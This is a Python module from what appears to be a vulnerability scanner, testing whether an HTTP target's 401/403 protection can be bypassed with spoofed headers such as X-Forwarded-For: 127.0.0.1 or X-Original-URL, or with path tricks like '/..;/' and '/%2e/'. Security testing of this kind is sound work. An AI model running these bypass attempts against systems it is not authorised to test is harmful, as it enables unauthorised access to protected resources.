"""Basic-auth bypass check — non-destructive.

Sends a plain GET; if 401/403, tries common bypass headers and path tricks
and confirms when one of them returns 200. Severity: high when confirmed.
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from base import AttackModule, Result


class AuthBasicBypass(AttackModule):
    name = "auth_basic_bypass"
    cve = None
    severity = "high"
    applies_to = ()  # any HTTP target
    kind = "http"

    HEADER_TRICKS = [
        ("X-Forwarded-For", "127.0.0.1"),
        ("X-Real-IP", "127.0.0.1"),
        ("X-Originating-IP", "127.0.0.1"),
        ("X-Custom-IP-Authorization", "127.0.0.1"),
        ("X-Forwarded-Host", "localhost"),
        ("X-Original-URL", "/"),
        ("X-Rewrite-URL", "/"),
    ]
    PATH_TRICKS = ["/..;/", "/%2e/", "/./"]

    def check(self, target: str, session) -> Result:
        base = target.rstrip("/")
        st, _h, _b = session.get(base + "/")
        if st not in (401, 403):
            return Result(module=self.name, target=target, confirmed=False,
                          severity=self.severity,
                          evidence=f"root not protected (status {st}); nothing to bypass")
        for hdr, val in self.HEADER_TRICKS:
            st2, _h2, _b2 = session.get(base + "/", headers={hdr: val})
            if st2 == 200:
                return Result(module=self.name, target=target, confirmed=True,
                              severity=self.severity,
                              evidence=f"bypass via header {hdr}: {val} -> 200")
        for path in self.PATH_TRICKS:
            st3, _h3, _b3 = session.get(base + path)
            if st3 == 200:
                return Result(module=self.name, target=target, confirmed=True,
                              severity=self.severity,
                              evidence=f"bypass via path {path} -> 200")
        return Result(module=self.name, target=target, confirmed=False,
                      severity=self.severity,
                      evidence=f"protected ({st}) and no bypass vector confirmed")
